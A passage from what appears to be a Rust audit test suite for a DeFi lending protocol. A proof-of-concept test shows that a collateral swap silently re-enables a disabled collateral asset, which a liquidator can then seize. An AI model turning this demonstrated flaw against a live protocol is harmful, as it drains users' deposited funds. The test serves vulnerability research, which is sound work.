    fund_and_supply(&s, &bob, &s.asset_b, 5_000 * ONE);
    s.router.set_user_use_reserve_as_coll(&bob, &s.asset_b, &false);
    s.router.borrow(&bob, &asset_c, &(7000 * ONE), &1u32, &0u32, &bob);
    s.router.swap_collateral(&bob, &s.asset_a, &s.asset_b, &(1000 * ONE), &1u128, &Some(h));
    assert!(coll_bit(&s, &bob, &s.asset_b), "swap re-enabled B");
    if keep_disabled {
        s.router.set_user_use_reserve_as_coll(&bob, &s.asset_b, &false);
    }
    set_price(&s, &asset_c, PRICE_ONE_DOLLAR * 17 / 10);
    assert!(s.router.get_user_account_data(&bob).health_factor < WAD_);
    let a_b = a_token::Client::new(&env, &s.a_token_b);
    let before = a_b.balance(&bob);
    let liq = Address::generate(&env);
    fund_and_approve(&s, &liq, &asset_c, 1000 * ONE);
    let ok = s.router.try_liquidation_call(&liq, &s.asset_b, &asset_c, &bob, &(1000 * ONE), &false).is_ok();
    (before, a_b.balance(&bob), ok)
}

#[test]
fn hunt_a08_swap_collateral_reenables_destination_s2_reenabled_b_is_seized() {
    let (before, after, ok) = a08_s2_run(false);
    std::println!("A08s2 re-enabled: aB {} -> {} (lost {})", before, after, before - after);
    assert!(ok);
    assert!(before - after >= (1785 * ONE) as i128 - 2, "1785 B seized from the re-enabled collateral");
    let (b2, a2, ok2) = a08_s2_run(true);
    std::println!("A08s2 kept disabled: liquidation on B ok={} aB {} -> {}", ok2, b2, a2);
    assert!(!ok2, "with B kept disabled, a liquidation on B is refused");
    assert_eq!(b2, a2);
}
